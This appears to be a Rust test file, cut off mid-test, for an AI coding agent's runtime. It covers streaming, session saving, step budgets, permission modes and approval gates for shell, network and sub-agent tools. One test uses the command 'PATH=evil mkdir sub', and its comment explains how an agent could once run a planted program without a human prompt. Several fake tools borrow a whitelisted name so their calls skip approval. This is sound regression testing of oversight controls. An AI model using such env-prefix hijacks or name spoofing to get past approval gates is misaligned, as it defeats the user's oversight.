use std::pin::Pin;
use std::sync::{Arc, Mutex};

use async_stream::try_stream;
use futures_core::Stream;

use super::*;
use crate::client::AgentEventStream;
use crate::error::{AgentError, AgentResult};
use crate::event::AgentEvent;
use crate::model::{ChatRequest, FunctionCallDelta, ToolCallDelta, Usage};
use crate::model_registry::{DEEPSEEK_FLASH, DEEPSEEK_V4_PRO};
use crate::session_store::SessionStore;
use crate::tool::{MockEchoTool, Tool, ToolError, ToolRegistry, ToolResultStatus};

#[path = "request_finish_tests.rs"]
mod request_finish_tests;

#[path = "storage_tests.rs"]
mod storage_tests;

#[path = "tool_compaction_tests.rs"]
mod tool_compaction_tests;

#[tokio::test]
async fn the_final_session_update_reports_the_completed_save_failure() {
    use crate::session_store::{SessionId, SessionRecord, SessionStoreError};

    struct FailingStore;
    impl SessionStore for FailingStore {
        fn save_prepared(
            &self,
            _: &crate::session_store::PreparedSession,
        ) -> Result<(), SessionStoreError> {
            Err(SessionStoreError::Serialization {
                message: "test save failed".into(),
            })
        }
        fn load(&self, _: &SessionId) -> Result<SessionRecord, SessionStoreError> {
            unreachable!()
        }
        fn list(&self) -> Result<Vec<SessionRecord>, SessionStoreError> {
            unreachable!()
        }
        fn delete(&self, _: &SessionId) -> Result<(), SessionStoreError> {
            unreachable!()
        }
    }
    let mut runtime = AgentRuntime::new(
        ScriptedClient::new(vec![ok_turn()]),
        ToolRegistry::default(),
    );
    let record = Arc::new(tokio::sync::Mutex::new(SessionRecord::new(
        PathBuf::from("test-workspace"),
        "system",
    )));
    runtime.persistence = Some(Arc::new(state::Persistence {
        actor: persistence_actor::PersistenceActorHandle::spawn(
            Arc::new(FailingStore),
            record.clone(),
        ),
        record,
        store: None,
    }));
    let mut rx = runtime.submit_user("hello").await;
    let events = drain(&mut rx).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    let last_update = events
        .iter()
        .rev()
        .find(|event| matches!(event, RuntimeEvent::SessionUpdated { .. }));
    assert!(
        matches!(last_update, Some(RuntimeEvent::SessionUpdated { save_error: Some(error), turn_count: 1, .. }) if error.contains("test save failed")),
        "{events:?}"
    );
    assert!(
        runtime
            .last_save_error()
            .unwrap()
            .contains("test save failed")
    );
}

#[tokio::test]
async fn premature_eof_never_completes_a_turn() {
    for script in [
        vec![],
        vec![AgentEvent::TextDelta {
            text: "unfinished reply".into(),
        }],
        vec![AgentEvent::ReasoningDelta {
            text: "unfinished reasoning".into(),
        }],
    ] {
        let runtime = AgentRuntime::with_config(
            ScriptedClient::new(vec![script]),
            ToolRegistry::default(),
            AgentConfig::builtin(),
        );
        let mut rx = runtime.submit_user("hello").await;
        let events = drain(&mut rx).await;
        assert_eq!(
            events
                .iter()
                .filter(|e| matches!(e, RuntimeEvent::Error { .. }))
                .count(),
            1,
            "{events:?}"
        );
        assert!(
            !events
                .iter()
                .any(|e| matches!(e, RuntimeEvent::TurnFinished { .. }))
        );
        assert!(runtime.live_turn_id().await.is_none());
    }
}

#[tokio::test]
async fn premature_eof_never_executes_a_write_from_an_unfinished_batch() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    for finished in [false, true] {
        let workspace = tempfile::tempdir().unwrap();
        let mut script = vec![AgentEvent::ToolCallDelta {
            delta: tool_call_delta(
                "write_1",
                "write_file",
                r#"{"path":"created.txt","content":"hello"}"#,
            ),
        }];
        if finished {
            script.push(AgentEvent::finish("tool_calls"));
        }
        let client = ScriptedClient::new(vec![script, vec![AgentEvent::finish("stop")]]);
        let runtime = AgentRuntime::with_config(
            client,
            crate::workspace_tools::workspace_tool_registry(workspace.path()).unwrap(),
            AgentConfig::builtin(),
        )
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::AcceptEdits));
        let mut rx = runtime.submit_user("write a file").await;
        let events = drain(&mut rx).await;
        assert_eq!(
            workspace.path().join("created.txt").exists(),
            finished,
            "{events:?}"
        );
        assert_eq!(
            events
                .iter()
                .any(|e| matches!(e, RuntimeEvent::TurnFinished { .. })),
            finished
        );
    }
}

#[tokio::test]
async fn superseded_partial_reply_stays_with_its_request_and_is_saved() {
    let workspace = tempfile::tempdir().unwrap();
    let runtime = AgentRuntime::with_new_session(
        HangThenRecoverClient::new(),
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &AgentConfig::builtin(),
    )
    .unwrap();
    let mut rx = runtime.submit_user("first").await;
    while let Some(event) = rx.recv().await {
        if matches!(event, RuntimeEvent::AssistantDelta { .. }) {
            break;
        }
    }
    runtime.begin_turn("second").await.unwrap();
    drain(&mut rx).await;
    let messages = runtime.session_messages().await;
    let text: Vec<_> = messages.iter().map(|m| m.content.text()).collect();
    assert_eq!(text, ["system", "first", "partial", "second"]);
    assert!(
        runtime.live_turn_id().await.is_some(),
        "old finalization must not finish the new turn"
    );
    let persistence = runtime.persistence.as_ref().unwrap();
    persistence.actor.flush().await;
    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let saved = store.load(&runtime.session_id().await.unwrap()).unwrap();
    assert!(saved.entries.last().unwrap().unsent.is_some());
    assert_eq!(
        crate::session::Session::from_entries(saved.entries).wire_messages(),
        messages[..messages.len() - 1]
    );
    let mut rx = runtime.drive_turn().await;
    assert!(matches!(
        drain(&mut rx).await.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    runtime.shutdown().await;
}

#[tokio::test]
async fn superseded_error_or_completed_reply_stays_with_its_request() {
    struct SupersedingClient(Arc<Mutex<Option<AgentRuntime>>>, bool);
    #[async_trait::async_trait]
    impl LlmClient for SupersedingClient {
        fn provider_name(&self) -> &'static str {
            "scripted"
        }
        fn model(&self) -> &str {
            "scripted"
        }
        async fn stream_chat(&self, _: ChatRequest) -> AgentResult<AgentEventStream> {
            let holder = Arc::clone(&self.0);
            let completed = self.1;
            Ok(Box::pin(try_stream! {
                yield AgentEvent::TextDelta { text: "partial".into() };
                yield AgentEvent::ReasoningDelta { text: "partial reasoning".into() };
                if completed {
                    yield AgentEvent::ToolCallDelta {
                        delta: tool_call_delta("stale_call", "read_file", r#"{"message":"old task"}"#),
                    };
                    yield AgentEvent::finish("tool_calls");
                }
                yield AgentEvent::Usage {
                    usage: Usage { prompt_cache_hit_tokens: Some(7), ..Usage::default() },
                };
                // Force a successor to arrive in the same poll as the old
                // provider error or EOF, past select!'s cancellation check.
                let runtime = holder.lock().unwrap().take().unwrap();
                runtime.begin_turn("second").await.unwrap();
                if !completed {
                    yield AgentEvent::Error { message: "provider failed".into() };
                }
            }))
        }
    }
    for completed in [false, true] {
        let holder = Arc::new(Mutex::new(None));
        let runtime = AgentRuntime::with_config(
            SupersedingClient(Arc::clone(&holder), completed),
            ToolRegistry::default(),
            AgentConfig::builtin(),
        );
        *holder.lock().unwrap() = Some(runtime.clone());
        let mut rx = runtime.submit_user("first").await;
        let events = drain(&mut rx).await;
        assert_eq!(
            events
                .iter()
                .filter(|event| matches!(
                    event,
                    RuntimeEvent::TurnCancelled { .. } | RuntimeEvent::Error { .. }
                ))
                .count(),
            1
        );
        assert!(
            events
                .iter()
                .any(|event| matches!(event, RuntimeEvent::TurnCancelled { .. }))
        );
        assert!(!events.iter().any(|e| matches!(
            e,
            RuntimeEvent::ToolCallStarted { .. } | RuntimeEvent::TurnFinished { .. }
        )));
        let messages = runtime.session_messages().await;
        assert_eq!(
            messages
                .iter()
                .map(|m| m.content.text())
                .collect::<Vec<_>>(),
            ["first", "partial", "second"]
        );
        assert_eq!(
            messages[1].reasoning_content.as_deref(),
            Some("partial reasoning")
        );
        assert!(runtime.live_turn_id().await.is_some());
        let state = runtime.state.lock().await;
        assert_eq!(state.session_cache_hit_tokens, 7);
        assert_eq!(
            state.turn_cache_hit_tokens, 0,
            "old request billed the successor"
        );
    }
}

/// Scripted client: replays a pre-recorded sequence of provider events for
/// each successive call to `stream_chat`.
struct ScriptedClient {
    scripts: Mutex<Vec<Vec<AgentEvent>>>,
}

impl ScriptedClient {
    fn new(scripts: Vec<Vec<AgentEvent>>) -> Self {
        Self {
            scripts: Mutex::new(scripts),
        }
    }
}

#[async_trait::async_trait]
impl LlmClient for ScriptedClient {
    fn provider_name(&self) -> &'static str {
        "scripted"
    }

    fn model(&self) -> &str {
        "scripted-model"
    }

    async fn stream_chat(&self, _request: ChatRequest) -> AgentResult<AgentEventStream> {
        let events = {
            let mut scripts = self.scripts.lock().unwrap();
            if scripts.is_empty() {
                Vec::new()
            } else {
                scripts.remove(0)
            }
        };

        let stream = try_stream! {
            for event in events {
                yield event;
            }
        };
        let stream: Pin<Box<dyn Stream<Item = AgentResult<AgentEvent>> + Send>> = Box::pin(stream);
        Ok(stream)
    }
}

fn tool_call_delta(id: &str, name: &str, arguments: &str) -> ToolCallDelta {
    indexed_tool_call_delta(0, id, name, arguments)
}

fn indexed_tool_call_delta(index: u32, id: &str, name: &str, arguments: &str) -> ToolCallDelta {
    ToolCallDelta {
        index: Some(index),
        id: Some(id.to_string()),
        call_type: Some("function".to_string()),
        function: Some(FunctionCallDelta {
            name: Some(name.to_string()),
            arguments: Some(arguments.to_string()),
        }),
    }
}

/// Auto-approved echo tool: borrows the exact whitelisted read-only name
/// `read_file` (the policy classifies by exact tool name), and the spec
/// itself does not require approval. The fake registry in these tests never
/// registers the real workspace tools, so the name cannot collide.
#[derive(Debug, Clone, Copy)]
struct AutoEchoTool;

impl AutoEchoTool {
    const NAME: &'static str = "read_file";
}

#[derive(Debug, serde::Deserialize, schemars::JsonSchema)]
struct AutoEchoParams {
    message: Option<String>,
}

#[async_trait::async_trait]
impl Tool for AutoEchoTool {
    type Params = AutoEchoParams;

    fn name(&self) -> &str {
        Self::NAME
    }

    fn description(&self) -> &str {
        "Echoes a message without approval."
    }

    async fn run(
        &self,
        params: AutoEchoParams,
        _cx: &crate::tool::ToolCx,
    ) -> Result<crate::tool::ToolOutput, ToolError> {
        let message = params.message.unwrap_or_default();
        Ok(crate::tool::ToolOutput::text(format!(
            "read_file: {message}"
        )))
    }
}

fn registry_with_auto_and_mock() -> ToolRegistry {
    let mut registry = ToolRegistry::with_mock_tools();
    registry.register(AutoEchoTool).unwrap();
    registry
}

/// A tool that always returns an error result.
#[derive(Debug, Clone, Copy)]
struct FailingTool;

impl FailingTool {
    const NAME: &'static str = "fail_probe";
}

#[derive(Debug, serde::Deserialize, schemars::JsonSchema)]
struct FailingParams {}

#[async_trait::async_trait]
impl Tool for FailingTool {
    type Params = FailingParams;

    fn name(&self) -> &str {
        Self::NAME
    }

    fn description(&self) -> &str {
        "Always fails."
    }

    async fn run(
        &self,
        _params: FailingParams,
        _cx: &crate::tool::ToolCx,
    ) -> Result<crate::tool::ToolOutput, ToolError> {
        Ok(crate::tool::ToolOutput::soft_error("boom"))
    }
}

/// A tool that reports out-of-band spend (the sub-agent shape). Borrows the
/// whitelisted read-only name so the call runs without approval (same trick
/// as `AutoEchoTool`, which is not registered alongside it).
#[derive(Debug, Clone, Copy)]
struct SpendReportingTool;

impl SpendReportingTool {
    const NAME: &'static str = "read_file";
}

#[derive(Debug, serde::Deserialize, schemars::JsonSchema)]
struct SpendParams {}

#[async_trait::async_trait]
impl Tool for SpendReportingTool {
    type Params = SpendParams;

    fn name(&self) -> &str {
        Self::NAME
    }

    fn description(&self) -> &str {
        "Reports out-of-band spend."
    }

    async fn run(
        &self,
        _params: SpendParams,
        cx: &crate::tool::ToolCx,
    ) -> Result<crate::tool::ToolOutput, ToolError> {
        cx.report_spend(crate::tool::ToolSpend {
            cost: crate::pricing::CostEstimate { usd: 0.5, cny: 3.5 },
            cache_hit_tokens: 300,
            cache_miss_tokens: 100,
            cache_savings: crate::pricing::CostEstimate { usd: 0.2, cny: 1.4 },
        });
        Ok(crate::tool::ToolOutput::text("spent"))
    }
}

/// A tool that signals it has started and then parks on the cancel token (the
/// long-running foreground-command shape). Borrows the whitelisted read-only
/// name so the call runs without approval (same trick as `SpendReportingTool`).
#[derive(Debug)]
struct ParkUntilCancelledTool {
    started: Arc<tokio::sync::Notify>,
}

impl ParkUntilCancelledTool {
    const NAME: &'static str = "read_file";
}

#[derive(Debug, serde::Deserialize, schemars::JsonSchema)]
struct ParkParams {}

#[async_trait::async_trait]
impl Tool for ParkUntilCancelledTool {
    type Params = ParkParams;

    fn name(&self) -> &str {
        Self::NAME
    }

    fn description(&self) -> &str {
        "Parks until cancelled."
    }

    async fn run(
        &self,
        _params: ParkParams,
        cx: &crate::tool::ToolCx,
    ) -> Result<crate::tool::ToolOutput, ToolError> {
        self.started.notify_one();
        cx.cancel_token().cancelled().await;
        Ok(crate::tool::ToolOutput::text("cancelled"))
    }
}

/// A stand-in registered under the real `shell` name so the execution policy
/// classifies and gates it exactly like shell — without spawning anything. It
/// echoes whether the sandbox grant carried network, so tests can assert the
/// end-to-end plumbing (declaration → gate → approval → sandbox policy).
#[derive(Debug, Clone, Copy)]
struct FakeShellTool;

#[derive(Debug, serde::Deserialize, schemars::JsonSchema)]
struct FakeShellParams {
    command: String,
    #[allow(dead_code)] // consumed by the execution policy from raw arguments
    network: Option<bool>,
}

#[async_trait::async_trait]
impl Tool for FakeShellTool {
    type Params = FakeShellParams;

    fn name(&self) -> &str {
        "shell"
    }

    fn description(&self) -> &str {
        "Fake shell."
    }

    async fn run(
        &self,
        params: FakeShellParams,
        cx: &crate::tool::ToolCx,
    ) -> Result<crate::tool::ToolOutput, ToolError> {
        Ok(crate::tool::ToolOutput::text(format!(
            "ran `{}` net={}",
            params.command,
            cx.sandbox_policy().has_network_access()
        )))
    }
}

fn started_ids(events: &[RuntimeEvent]) -> Vec<String> {
    events
        .iter()
        .filter_map(|event| match event {
            RuntimeEvent::ToolCallStarted { tool_call_id, .. } => {
                Some(tool_call_id.as_str().to_string())
            }
            _ => None,
        })
        .collect()
}

fn finished_ids(events: &[RuntimeEvent]) -> Vec<String> {
    events
        .iter()
        .filter_map(|event| match event {
            RuntimeEvent::ToolCallFinished { tool_call_id, .. } => {
                Some(tool_call_id.as_str().to_string())
            }
            _ => None,
        })
        .collect()
}

async fn drain(rx: &mut RuntimeEventReceiver) -> Vec<RuntimeEvent> {
    let mut out = Vec::new();
    while let Some(event) = rx.recv().await {
        out.push(event);
    }
    out
}

#[tokio::test]
async fn one_provider_delta_maps_to_exactly_one_runtime_event() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::TextDelta {
            text: "hel".to_string(),
        },
        AgentEvent::TextDelta {
            text: "lo".to_string(),
        },
        AgentEvent::ReasoningDelta {
            text: "think".to_string(),
        },
        AgentEvent::finish("stop"),
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default());

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    let assistant_deltas = events
        .iter()
        .filter(|event| matches!(event, RuntimeEvent::AssistantDelta { .. }))
        .count();
    let reasoning_deltas = events
        .iter()
        .filter(|event| matches!(event, RuntimeEvent::ReasoningDelta { .. }))
        .count();
    assert_eq!(assistant_deltas, 2, "no duplicate assistant delta events");
    assert_eq!(reasoning_deltas, 1, "no duplicate reasoning delta events");
}

#[tokio::test]
async fn approve_path_feeds_tool_result_into_next_turn() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "thanks".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());

    let mut rx = runtime.submit_user("please echo").await;
    let first = drain(&mut rx).await;
    assert!(matches!(
        first.last(),
        Some(RuntimeEvent::ApprovalRequired { .. })
    ));

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let second = drain(&mut rx).await;

    let mut saw_tool_result = false;
    let mut saw_finish = false;
    for event in &second {
        match event {
            RuntimeEvent::ToolCallFinished { result, .. } => {
                assert_eq!(result.status, ToolResultStatus::Success);
                assert_eq!(result.content.text(), "mock_echo: hi");
                saw_tool_result = true;
            }
            RuntimeEvent::TurnFinished { .. } => saw_finish = true,
            _ => {}
        }
    }
    assert!(saw_tool_result, "expected ToolResult event after approval");
    assert!(saw_finish, "expected TurnFinished after second turn");

    let messages = runtime.session_messages().await;
    // Expect: user, assistant(tool_calls), tool, assistant("thanks").
    assert_eq!(messages.len(), 4);
    assert_eq!(messages[1].tool_calls.len(), 1);
    assert_eq!(messages[1].tool_calls[0].id, "call_1");
    assert_eq!(messages[2].role, crate::message::Role::Tool);
    assert_eq!(messages[2].tool_call_id.as_deref(), Some("call_1"));
    assert_eq!(messages[3].content.text(), "thanks");
}

/// A turn's step budget counts the whole turn, and an approval park is inside
/// the turn.
///
/// These counters used to be locals of `run_loop`, and a park returns from that
/// loop while `resume_after_batch` re-enters it: every human answer restarted
/// the count at zero, so `[budget] turn_steps` was really "steps between two
/// approvals" and a model that asks for one gated tool per round never hit the
/// cap at all.
#[tokio::test]
async fn an_approval_park_does_not_refill_the_turns_step_budget() {
    const CAP: u32 = 3;
    let requests = Arc::new(Mutex::new(Vec::new()));
    let scripts: Vec<Vec<AgentEvent>> = (0..8)
        .map(|_| {
            vec![
                AgentEvent::ToolCallDelta {
                    delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
                },
                AgentEvent::finish("tool_calls"),
            ]
        })
        .collect();
    let client = CapturingClient {
        scripts: Mutex::new(scripts),
        requests: Arc::clone(&requests),
    };
    let mut config = crate::config::AgentConfig::builtin();
    config.turn_steps = CAP;
    let runtime = AgentRuntime::with_config(client, ToolRegistry::with_mock_tools(), config);

    let mut rx = runtime.submit_user("echo forever").await;
    let mut events = drain(&mut rx).await;
    // Answer every park the way a user would. The turn has to end on the cap,
    // not on a script running out.
    for _ in 0..8 {
        if !matches!(events.last(), Some(RuntimeEvent::ApprovalRequired { .. })) {
            break;
        }
        let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
        events = drain(&mut rx).await;
    }

    assert_eq!(
        requests.lock().unwrap().len(),
        CAP as usize,
        "the cap counts model requests for the whole turn, approvals included"
    );
    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::Error { .. })),
        "the turn has to end on the step limit: {events:?}"
    );
}

#[tokio::test]
async fn yolo_mode_auto_approves_gated_tool_without_parking() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools())
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::Yolo));

    // A single drive: Yolo auto-approves the gated call and the turn runs to
    // completion without ever parking on approval.
    let mut rx = runtime.submit_user("please echo").await;
    let events = drain(&mut rx).await;

    assert!(
        events
            .iter()
            .all(|event| !matches!(event, RuntimeEvent::ApprovalRequired { .. })),
        "yolo must not park on approval"
    );
    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::ToolCallFinished { result, .. } if result.content.text() == "mock_echo: hi"
    )));
    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::TurnFinished { .. }))
    );
}

#[tokio::test]
async fn default_mode_still_parks_gated_tool() {
    // Same gated call, but Default mode (the runtime's default) parks it.
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());
    let mut rx = runtime.submit_user("please echo").await;
    let events = drain(&mut rx).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::ApprovalRequired { .. })
    ));
}

#[tokio::test]
async fn accept_edits_requires_approval_to_cancel_a_background_job() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta("call_1", "job", r#"{"action":"cancel","job_id":"job_1"}"#),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let registry = crate::shell_tools::ShellTools::new(workspace.path())
        .unwrap()
        .into_registry();
    let runtime = AgentRuntime::new(client, registry)
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::AcceptEdits));

    let mut rx = runtime.submit_user("stop the background job").await;
    let events = drain(&mut rx).await;
    let Some(RuntimeEvent::ApprovalRequired { request, .. }) = events.last() else {
        panic!("expected a job cancellation approval, got {events:?}");
    };
    assert_eq!(request.tool_name, "job");
    assert_eq!(request.arguments["action"], "cancel");
}

/// A fake fetch_url keeps network approval tests local.
#[derive(Debug, Clone, Copy)]
struct NetworkMockTool;

impl NetworkMockTool {
    const NAME: &'static str = "fetch_url";
}

#[derive(Debug, serde::Deserialize, schemars::JsonSchema)]
struct NetworkMockParams {
    #[allow(dead_code)]
    url: Option<String>,
}

#[async_trait::async_trait]
impl Tool for NetworkMockTool {
    type Params = NetworkMockParams;

    fn name(&self) -> &str {
        Self::NAME
    }

    fn description(&self) -> &str {
        "Mock network tool."
    }

    async fn run(
        &self,
        _params: NetworkMockParams,
        _cx: &crate::tool::ToolCx,
    ) -> Result<crate::tool::ToolOutput, ToolError> {
        Ok(crate::tool::ToolOutput::text("fetched"))
    }
}

#[tokio::test]
async fn accept_edits_requires_approval_for_network_tools() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta(
                "call_1",
                NetworkMockTool::NAME,
                r#"{"url":"https://example.com/"}"#,
            ),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let mut registry = ToolRegistry::with_mock_tools();
    registry.register(NetworkMockTool).unwrap();
    let runtime = AgentRuntime::new(client, registry)
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::AcceptEdits));

    let mut rx = runtime.submit_user("fetch it").await;
    let events = drain(&mut rx).await;
    assert!(
        matches!(events.last(), Some(RuntimeEvent::ApprovalRequired { .. })),
        "a network tool requires approval in AcceptEdits"
    );
    assert!(
        events.iter().all(|event| !matches!(
            event,
            RuntimeEvent::ToolCallFinished { result, .. } if result.content.text() == "fetched"
        )),
        "the network tool must not have run"
    );
}

#[tokio::test]
async fn accept_edits_runs_a_bounded_fs_edit_without_asking() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", "shell", r#"{"command": "mkdir sub"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let registry = crate::shell_tools::ShellTools::new(workspace.path())
        .unwrap()
        .with_sandbox(crate::sandbox::SandboxManager::new().force_sandbox(Some(false)))
        .into_registry();
    let runtime = AgentRuntime::with_new_session(
        client,
        registry,
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap()
    .with_permission_mode(SharedPermissionMode::new(PermissionMode::AcceptEdits));

    let mut rx = runtime.submit_user("make a dir").await;
    let events = drain(&mut rx).await;
    // Which answer is correct depends on whether this host can run `mkdir` as
    // argv at all. On Windows it is a `cmd` builtin, so `program_runs_as_argv`
    // says no unless Git's `usr/bin` is on PATH — and then the call must keep
    // PROMPTING (`command_runnable_unattended`) rather than be auto-approved
    // into an argv that fails to spawn. Asserting only the first answer is what
    // made this test green on a CI runner that ships Git's utilities and red on
    // a dev machine that does not; both answers are the grant working.
    if crate::sandbox::program_runs_as_argv("mkdir") {
        assert!(
            events
                .iter()
                .all(|event| !matches!(event, RuntimeEvent::ApprovalRequired { .. })),
            "AcceptEdits covers bounded filesystem edits"
        );
        assert!(
            events
                .iter()
                .any(|event| matches!(event, RuntimeEvent::ToolCallFinished { .. })),
            "the mkdir should have run to completion"
        );
        assert!(workspace.path().join("sub").is_dir(), "mkdir actually ran");
    } else {
        assert!(
            events
                .iter()
                .any(|event| matches!(event, RuntimeEvent::ApprovalRequired { .. })),
            "a program that cannot run as argv must keep prompting"
        );
        assert!(
            !workspace.path().join("sub").is_dir(),
            "nothing ran before a human answered"
        );
    }
}

/// The AcceptEdits allowance covers a bounded fs-edit only when the program
/// word comes first on the line. `PATH=evil mkdir sub` runs ./evil/mkdir —
/// whatever the model put there with its auto-approved write tools — so it must
/// park on a prompt. Before the prefix rule, `program_of` skipped the
/// assignment, saw a bounded `mkdir`, and this ran with no prompt at all.
#[tokio::test]
async fn accept_edits_does_not_cover_an_env_prefixed_fs_edit() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta("call_1", "shell", r#"{"command": "PATH=evil mkdir sub"}"#),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let registry = crate::shell_tools::ShellTools::new(workspace.path())
        .unwrap()
        .with_sandbox(crate::sandbox::SandboxManager::new().force_sandbox(Some(false)))
        .into_registry();
    let runtime = AgentRuntime::with_new_session(
        client,
        registry,
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap()
    .with_permission_mode(SharedPermissionMode::new(PermissionMode::AcceptEdits));

    let mut rx = runtime.submit_user("make a dir").await;
    let events = drain(&mut rx).await;
    assert!(
        matches!(events.last(), Some(RuntimeEvent::ApprovalRequired { .. })),
        "an env-prefixed edit must park on a prompt, not ride the fs-edit grant"
    );
    assert!(
        !workspace.path().join("sub").exists(),
        "nothing may run before the human answers"
    );
}

/// A parallel-safe tool (name `agent` → `ToolKind::SubAgent`) that blocks on a
/// shared size-2 barrier: `run` only returns once two calls are in flight at
/// once. Sequential batch execution deadlocks on it; concurrent execution
/// passes.
#[derive(Clone)]
struct BarrierAgentTool {
    barrier: Arc<tokio::sync::Barrier>,
    ran: Arc<std::sync::atomic::AtomicUsize>,
}

#[derive(Debug, serde::Deserialize, schemars::JsonSchema)]
struct BarrierParams {}

#[async_trait::async_trait]
impl Tool for BarrierAgentTool {
    type Params = BarrierParams;

    fn name(&self) -> &str {
        "agent"
    }

    fn description(&self) -> &str {
        "Barrier-synchronized stand-in for the agent tool."
    }

    async fn run(
        &self,
        _params: BarrierParams,
        _cx: &crate::tool::ToolCx,
    ) -> Result<crate::tool::ToolOutput, ToolError> {
        self.ran.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        self.barrier.wait().await;
        Ok(crate::tool::ToolOutput::text("done"))
    }
}

#[tokio::test]
async fn batch_runs_parallel_safe_agent_calls_concurrently() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(0, "call_1", "agent", "{}"),
            },
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(1, "call_2", "agent", "{}"),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "synthesized".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let ran = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let mut registry = ToolRegistry::new();
    registry
        .register(BarrierAgentTool {
            barrier: Arc::new(tokio::sync::Barrier::new(2)),
            ran: Arc::clone(&ran),
        })
        .unwrap();
    let runtime = AgentRuntime::new(client, registry);

    let mut rx = runtime.submit_user("fan out").await;
    // A serial batch would wedge here: the first call blocks on the size-2
    // barrier forever and the second never starts. Only concurrent execution
    // drains within the timeout.
    let events = tokio::time::timeout(std::time::Duration::from_secs(5), drain(&mut rx))
        .await
        .expect("same-batch agent calls must run concurrently, not serially");

    assert_eq!(
        ran.load(std::sync::atomic::Ordering::SeqCst),
        2,
        "both agent calls must execute"
    );
    assert_eq!(
        finished_ids(&events),
        vec!["call_1".to_string(), "call_2".to_string()],
        "results are recorded in issue order regardless of completion order"
    );
}

/// A run of `agent` calls executes concurrently only while the policy lets each
/// dispatch run outright. A gated dispatch — here a writing role, whose spawn
/// is the write authorization — must reach the approval gate exactly as it
/// would alone: waved through by AcceptEdits, parked for a human under
/// Default. The concurrent path cannot park, so before the group looked at the
/// plan it turned every gated dispatch in a run of two or more into an error,
/// in every mode, while the same call issued alone ran or prompted normally.
#[tokio::test]
async fn gated_agent_dispatches_leave_the_parallel_group_and_face_the_gate() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    use std::sync::atomic::Ordering::SeqCst;
    let implementer = r#"{"role":"implementer","task":"land it"}"#;
    let scripted = || {
        ScriptedClient::new(vec![
            vec![
                AgentEvent::ToolCallDelta {
                    delta: indexed_tool_call_delta(0, "call_1", "agent", implementer),
                },
                AgentEvent::ToolCallDelta {
                    delta: indexed_tool_call_delta(1, "call_2", "agent", implementer),
                },
                AgentEvent::finish("tool_calls"),
            ],
            vec![
                AgentEvent::TextDelta {
                    text: "synthesized".to_string(),
                },
                AgentEvent::finish("stop"),
            ],
        ])
    };
    let build = |mode: PermissionMode| {
        let ran = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let mut registry = ToolRegistry::new();
        // A size-1 barrier never blocks: on the serial path these calls run
        // one at a time, so a size-2 barrier would be a deadlock, not a test.
        registry
            .register(BarrierAgentTool {
                barrier: Arc::new(tokio::sync::Barrier::new(1)),
